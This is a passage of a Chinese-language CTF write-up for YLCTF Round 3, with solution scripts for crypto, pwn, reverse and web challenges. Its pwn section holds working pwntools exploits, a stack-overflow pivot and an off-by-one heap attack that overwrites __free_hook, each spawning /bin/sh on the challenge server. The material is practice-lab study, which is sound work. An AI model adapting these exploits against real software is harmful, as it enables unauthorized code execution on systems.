        num2_match = re.search(r'num2=(\d+)', data)
        num3_match = re.search(r'num3=(\d+)', data)

        if N_match and num1_match and num2_match and num3_match:
            N = int(N_match.group(1))
            num1 = int(num1_match.group(1))
            num2 = int(num2_match.group(1))
            num3 = int(num3_match.group(1))

            # 使用 LCG 解密函数找到 seed
            seed, a, b = find_seed(N, num1, num2, num3)

            if seed is not None:
                p.sendline(str(seed))
                response = p.recvuntil("success!".encode())
                print(response.decode())
            else:
                print("无法找到种子")
p.interactive()
```

##### [Round 3] QWQ

明显的颜文字，转一下再base解密即可

![qwq](./images/33.webp)

#### Misc

##### [Round 3] Blackdoor

一个文件夹，用d盾扫一下发现危险文件，里面有MD5值，套一下得到flag

#### Pwn

##### [Round 3] Secret

附件ida打开输入nc连接输入密文`SuperSecretPassword`得到flag

##### [Round 3] ezstack3

先看mian和vuln,再观察system利用栈溢出漏洞首先发送填充数据以覆盖返回地址，然后接收 EBP 地址并计算其偏移。接着构造 payload，调用 `system` 函数执行 `/bin/sh`，最终获得交互式 shell。

```python
from pwn import *

p = remote('challenge.yuanloo.com', 32407)
context(os='linux', arch='i386', log_level='debug')

p.recvuntil(b'Welcome to YLCTF stack3')
p.send(b'a' * 0x30)
p.recvuntil(b'a' * 0x30)

ebp = u32(p.recv(4)) - 16
p.recvuntil(b'pwn!')

p.send(
    p32(0x080490C0) +    # system
    p32(0) +            # argument for system
    p32(ebp - 36) +     # return address
    b'/bin/sh\x00' +
    b'a' * 28 +
    p32(ebp - 52) +     # old EBP
    p32(0x08049324)     # leave_ret
)
p.interactive()
```

![stack3](./images/34.webp)

##### [Round 3] null

利用了 off-by-one 漏洞，通过 `edit` 函数实现堆块重叠，进而修改前一个堆块的 `fd` 指针以覆盖 `free_hook`。当再次释放该堆块时，程序会调用 `free_hook` 指向的地址，执行 `system` 函数，从而获取权限并启动一个 shell。

```python
from pwn import *

context.os = 'linux'
context.arch = 'amd64'
context.log_level = 'debug'

def print_info(x): print('\x1b[01;38;5;214m' + x + '\x1b[0m')

def print_error(x): print('\x1b[01;38;5;1m' + x + '\x1b[0m')

class Exploit:
    def __init__(self, is_remote=True):
        self.elf = ELF('./pwn')
        self.libc = ELF('./libc-2.27.so')

        if is_remote:
            self.p = remote('challenge.yuanloo.com', 39010)
        else:
            self.p = process('./pwn')

        self.libc_base = 0
        self.malloc_hook = 0
        self.free_hook = 0
        self.system = 0
        self.bin_sh = 0
    def get_addr64(self):
        return u64(self.p.recvuntil(b"\x7f")[-6:].ljust(8, b'\x00'))

    def get_libc_offsets(self):
        self.malloc_hook = self.libc_base + self.libc.sym['__malloc_hook']
        self.free_hook = self.libc_base + self.libc.sym['__free_hook']
        self.system = self.libc_base + self.libc.sym['system']
        self.bin_sh = self.libc_base + next(self.libc.search(b"/bin/sh\x00"))

    # Heap operations
    def add(self, index, size):
        self.p.recvuntil(b':')
        self.p.sendline(str(1))
        self.p.recvuntil(b"Index: ")
        self.p.sendline(str(index))
        self.p.recvuntil(b"Size ")
        self.p.sendline(str(size))

    def free(self, index):
        self.p.recvuntil(b':')
        self.p.sendline(str(4))
        self.p.recvuntil(b"Index: ")
        self.p.sendline(str(index))

    def show(self, index):
        self.p.recvuntil(b':')
        self.p.sendline(str(3))
        self.p.recvuntil(b"Index: ")
        self.p.sendline(str(index))

    def edit(self, index, content):
        self.p.recvuntil(b':')
        self.p.sendline(str(2))
        self.p.recvuntil(b"Index: ")
        self.p.sendline(str(index))
        self.p.recvuntil(b"Content: ")
        self.p.sendline(content)

    def exploit(self):
        # Initial heap setup
        for i in range(9):
            self.add(i, 0x90)

        for i in range(8):
            self.free(i)

        for i in range(7):
            self.add(i, 0x90)
        self.add(7, 0x88)

        self.show(7)
        self.libc_base = self.get_addr64() - 4111664
        print_info(f"Libc base: {hex(self.libc_base)}")
        self.get_libc_offsets()

        self.add(9, 0x18)
        self.add(10, 0x68)
        self.add(11, 0x68)
        self.add(12, 0x68)
        self.add(13, 0x18)

        self.edit(9, b'a' * 0x18 + p8(0xe1))
        self.free(10)
        self.add(10, 0xd8)
        self.free(12)
        self.free(11)

        self.edit(10, b'\x00' * 0x68 + p64(0x71) + p64(self.free_hook))
        self.add(14, 0x68)
        self.add(15, 0x68)
        self.edit(15, p64(self.system))

        self.edit(9, b'/bin/sh\x00')
        self.free(9)

        self.p.interactive()

def main():
    exp = Exploit(is_remote=True)
    exp.exploit()

if __name__ == "__main__":
    main()
```

![null](./images/35.webp)

#### Re

##### [Round 3] ezmaze(一血)

```python
import hashlib
from collections import deque

def visualize_maze(maze_str, width=10):
    """Visualize the maze in a grid format."""
    return '\n'.join(maze_str[i:i + width] for i in range(0, len(maze_str), width))

def is_valid_move(maze, pos):
    """Check if the current position is valid."""
    return 0 <= pos < len(maze) and maze[pos] in ['+', 'F']

def solve_maze():
    maze = "*****++*********+******+*++******+++*****F*+*******+*+++*****+***++****+***+*****+***+*+***+++++++************"
    start_pos = 5
    moves = {'w': -10, 's': 10, 'a': -1, 'd': 1}

    queue = deque([(start_pos, "")])
    visited = {start_pos}

    while queue:
        pos, path = queue.popleft()

        if maze[pos] == 'F':
            return path

        for move_char, move_val in moves.items():
            new_pos = pos
            while is_valid_move(maze, new_pos + move_val):
                new_pos += move_val
                if new_pos not in visited:
                    visited.add(new_pos)
                    queue.append((new_pos, path + move_char))

    return None

def verify_solution(solution):
    maze = "*****++*********+******+*++******+++*****F*+*******+*+++*****+***++****+***+*****+***+*+***+++++++************"
    pos = 5
    move_map = {'w': -10, 's': 10, 'a': -1, 'd': 1}

    for action in solution:
        move = move_map[action]
        while is_valid_move(maze, pos + move):
            pos += move

    return maze[pos] == 'F'

def main():
    solution = solve_maze()
    print(f"Found solution path: {solution}")

    if verify_solution(solution):
        print("Solution verified: Valid!")
    else:
        print("Solution verification failed!")
        return

    flag = "YLCTF{" + hashlib.md5(solution.encode()).hexdigest() + "}"
    print("\nMaze visualization (10x10 grid):")
    print(visualize_maze("*****++*********+******+*++******+++*****F*+*******+*+++*****+***++****+***+*****+***+*+***+++++++************"))
    print("\nFinal flag:", flag)

if __name__ == "__main__":
    main()
```

##### [Round 3] CASE

```python
from pwn import *
import ctypes
import time

# 加载 libc
libc = ctypes.CDLL("libc.so.6")

# 连接到靶机
p = remote("challenge.yuanloo.com", 30037)

# 用于保存加密值
enc = []

for _ in range(43):
    response = p.recvuntil(b',')
    enc.append(response.strip().decode().rstrip(','))

print("Encrypted values:", enc)

enc_values = [int(x, 16) for x in enc]

# 用于保存解密的结果
decrypted = []

seed = int(time.time())
libc.srand(seed)

for i in range(len(enc_values)):
    v5 = libc.rand()
    original_char = (enc_values[i] ^ (v5 % 255))

    # 反向映射字符
    if 65 <= original_char <= 90:  # A-Z
        decrypted_char = chr((original_char + 52 - 65) % 26 + 65)
    elif 97 <= original_char <= 122:  # a-z
        decrypted_char = chr((original_char + 84 - 97) % 26 + 97)
    else:
        decrypted_char = chr(original_char)

    decrypted.append(decrypted_char)

# 输出解密结果
print("Decrypted value:", ''.join(decrypted))

# 关闭连接
p.close()
```

不知道具体的原理，要得到flag的话外面需要rot13内部需要rot7才能得到正确的flag，不太明白re，里面是根据uuid的特性得到的

![case](./images/36.webp)

#### Web

##### [Round 3] 404

`/script.js`有提示，然后

![404](./images/37.webp)

解密，最后在网页写个py交互一下

```python
import requests
from bs4 import BeautifulSoup

session = requests.Session()

url = 'http://challenge.yuanloo.com:33968/ca.php'
response = session.get(url)
soup = BeautifulSoup(response.text, 'html.parser')

pre_content = soup.find('pre').text.strip()

pre_content = pre_content.replace('$temp1', 'temp1').replace('$temp2', 'temp2').replace('$temp3', 'temp3').replace('$temp4', 'temp4').replace('$answer', 'answer')
pre_content = pre_content.replace('log', 'math.log').replace('sqrt', 'math.sqrt').replace('pow', 'math.pow').replace('sin', 'math.sin').replace('cos', 'math.cos').replace('tan', 'math.tan').replace('exp', 'math.exp').replace('abs', 'abs')

# 计算表达式
exec(pre_content)

# 输出最终答案，保留两位小数
final_answer = round(answer, 2)
print(f"答案: {final_answer:.2f}")

# 准备 POST 请求的数据
data = {
    'user_answer': final_answer
}

post_url = 'http://challenge.yuanloo.com:33968/ca.php'
response = session.post(post_url, data=data)

print(f"POST 请求的响应: {response.text}")
```

##### [Round 3] PRead

目录穿越

![pread](./images/38.webp)
